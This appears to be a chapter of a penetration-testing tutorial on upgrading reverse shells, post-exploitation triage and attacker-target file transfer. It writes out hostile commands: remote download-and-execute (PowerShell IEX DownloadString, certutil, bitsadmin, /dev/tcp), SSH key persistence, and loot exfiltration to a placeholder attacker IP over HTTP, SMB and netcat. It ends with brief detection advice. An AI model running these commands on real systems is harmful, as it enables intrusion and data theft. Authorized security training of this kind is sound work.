---
title: "Shells, Post-Exploitation Triage & Universal File Transfers"
description: "Stabilizing reverse shells, fast initial situational awareness, and reliable Windows/Linux file transfer methods using native binaries, LOLBins, HTTP/SMB/SSH, and encrypted channels."
chapter: 4
phase: "Initial Access & Transfer"
difficulty: "foundational"
order: 4
tags: ["shells", "file-transfer", "lolbins", "post-exploitation", "linux", "windows"]
relatedLinks:
  - label: "Metasploit & Meterpreter Post-Exploitation"
    href: "/blog/metasploit-post-exploitation/"
  - label: "DevHub — HTB Walkthrough"
    href: "/labs/devhub/"
---

## 1. Stabilizing Reverse Shells

Raw netcat shells lack tab completion, arrow-key history, job control, and crash immediately on `Ctrl+C`. Always upgrade immediately—or transition to SSH / WinRM where credentials or key injection is permitted.

### Linux PTY Upgrade

```bash
# On target (inside raw shell)
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Press Ctrl+Z to background

# On attacker terminal
stty raw -echo; fg
# Press Enter twice, then restore terminal dimensions
export TERM=xterm
stty rows 40 cols 140
```

### SSH Key Persistence (Authorized Labs / Linux)

When SSH (`22/tcp`) is reachable and authorized, installing a temporary operator key gives a reliable multiplexed session with native `scp`/port forwarding:

```bash
# Attacker
ssh-keygen -t ed25519 -f ~/.ssh/op_ed25519 -N ""
cat ~/.ssh/op_ed25519.pub

# Target
mkdir -p ~/.ssh && chmod 700 ~/.ssh
echo '<PUBLIC_KEY>' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
```

> **OPSEC:** On real engagements, clean up any temporary keys or files placed on disk during teardown and document every artifact created.

---

## 2. First 60 Seconds: Initial Triage

Before running automated scanners (`LinPEAS`/`WinPEAS`), run fast native commands to orient yourself without triggering noisy behavioral alerts.

| Goal | Linux | Windows (`cmd` / `powershell`) |
|---|---|---|
| Identity & groups | `id; whoami; groups` | `whoami /all` |
| OS & kernel version | `uname -a; cat /etc/os-release` | `systeminfo \| findstr /B /C:"OS Name" /C:"OS Version"` |
| Network & routes | `ip a; ip route; ss -lntp` | `ipconfig /all; route print; netstat -ano` |
| Running processes | `ps auxf` | `tasklist /v` or `Get-Process` |
| Domain context | `realm list; cat /etc/krb5.conf` | `echo %USERDNSDOMAIN%; nltest /dsgetdc:%USERDNSDOMAIN%` |
| Quick privilege hints | `sudo -l 2>/dev/null` | `whoami /priv; whoami /groups` |

---

## 3. Universal File Transfers (Linux & Windows)

Getting enumeration scripts, static binaries, or loot across restricted networks is a core operational skill. Always match the transport to the **allowed egress protocol** and **defensive monitoring posture**.

### Attacker-Side Servers

```bash
# HTTP server (Python)
python3 -m http.server 8000

# HTTPS server (self-signed TLS for encrypted transit)
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 1 -nodes -subj "/CN=cdn"
python3 -c "import http.server, ssl; s=http.server.HTTPServer(('0.0.0.0',443), http.server.SimpleHTTPRequestHandler); c=ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER); c.load_cert_chain('cert.pem','key.pem'); s.socket=c.wrap_socket(s.socket,server_side=True); s.serve_forever()"

# SMB server (Impacket — ideal for Windows copy/UNC execution)
impacket-smbserver share . -smb2support -user op -password 'StrongPass!123'

# Upload receiver (HTTP PUT via curl or Python uploadserver)
python3 -m uploadserver 8001
```

### Linux Target Downloads

```bash
# Standard HTTP/HTTPS
curl -fsSL http://<ATTACKER_IP>:8000/linpeas.sh -o /tmp/lp.sh
wget -q http://<ATTACKER_IP>:8000/linpeas.sh -O /tmp/lp.sh

# Pure Bash (/dev/tcp — works with zero curl/wget/python)
exec 3<>/dev/tcp/<ATTACKER_IP>/8000
echo -e "GET /tool HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n" >&3
cat <&3 > /tmp/tool

# Base64 copy-paste (air-gapped interactive shell)
# Attacker: base64 -w 0 tool
echo '<BASE64>' | base64 -d > /tmp/tool && chmod +x /tmp/tool
```

### Windows Target Downloads & LOLBins

| Method | Command | Notes |
|---|---|---|
| **PowerShell (disk)** | `iwr -Uri http://<IP>:8000/t.exe -OutFile C:\Temp\t.exe` | Works in PS 3+; check AMSI/CLM |
| **PowerShell (memory)** | `IEX (New-Object Net.WebClient).DownloadString('http://<IP>:8000/s.ps1')` | Avoids disk drop; heavily inspected by AMSI |
| **curl.exe** | `curl.exe -s http://<IP>:8000/t.exe -o C:\Temp\t.exe` | Built into Windows 10 1803+ & Server 2019+ |
| **certutil.exe** | `certutil.exe -urlcache -split -f http://<IP>:8000/t.exe C:\Temp\t.exe` | Classic LOLBin; **heavily alerted** by EDR/Defender |
| **bitsadmin.exe** | `bitsadmin /transfer job /download /priority high http://<IP>:8000/t.exe C:\Temp\t.exe` | Slower; logged via BITS-Client operational log |
| **SMB copy** | `copy \\<IP>\share\t.exe C:\Temp\t.exe` | Requires TCP 445 egress (often blocked externally) |
| **Net use (auth SMB)** | `net use Z: \\<IP>\share /user:op StrongPass!123` | Avoids anonymous SMB restrictions |

### Exfiltrating Loot Back to Operator

```powershell
# PowerShell HTTP POST upload
Invoke-RestMethod -Uri http://<ATTACKER_IP>:8001/upload -Method Post -InFile C:\Temp\loot.zip

# SMB direct copy
copy C:\Temp\loot.zip \\<ATTACKER_IP>\share\loot.zip
```

```bash
# Encrypted transfer with OpenSSL + netcat
# Attacker (receiver)
nc -lvnp 9001 | openssl enc -d -aes-256-cbc -pbkdf2 -k 'OpSecret!' -out loot.tar.gz
# Target (sender)
tar czf - /path/to/loot | openssl enc -e -aes-256-cbc -pbkdf2 -k 'OpSecret!' | nc <ATTACKER_IP> 9001
```

---

## 4. Living Off The Land (LOLBins / GTFOBins)

Native signed binaries blend into baseline activity better than dropped unsigned tools, though modern EDRs monitor abnormal **parent-child chains** and **command-line flags** aggressively.

- **Windows**: `rundll32.exe`, `regsvr32.exe`, `mshta.exe`, `msbuild.exe`, `installutil.exe`, `certutil.exe`, `forfiles.exe`, `powershell.exe` (prefer [LOLBAS](https://lolbas-project.github.io/) for current signed binaries).
- **Linux**: `find`, `tar`, `python3`, `perl`, `awk`, `socat`, `openssl` (reference [GTFOBins](https://gtfobins.github.io/)).

> **Warning:** Dropping `certutil.exe -urlcache` or `powershell -enc` directly triggers high-confidence detections in almost every modern SIEM and EDR. Prefer HTTPS transfers, clean `curl.exe`, or authenticated SMB inside isolated labs, and document your execution path.

---

## 5. Defensive Detection

- Monitor **Sysmon Event ID 1** (Process Create) for `certutil`, `bitsadmin`, `mshta`, and `powershell` executing outbound network flags.
- Track **Sysmon Event ID 11** (File Create) in user-writable staging paths (`C:\Users\Public`, `C:\Windows\Temp`, `/tmp`, `/dev/shm`).
- Block outbound TCP `445` at the perimeter to prevent both SMB exfiltration and accidental Net-NTLMv2 coercion.

---

## Next Step

With a stable shell and transfer strategy ready, advance to **Chapter 05: Windows Privilege Escalation** (or **Chapter 06** for Linux hosts).
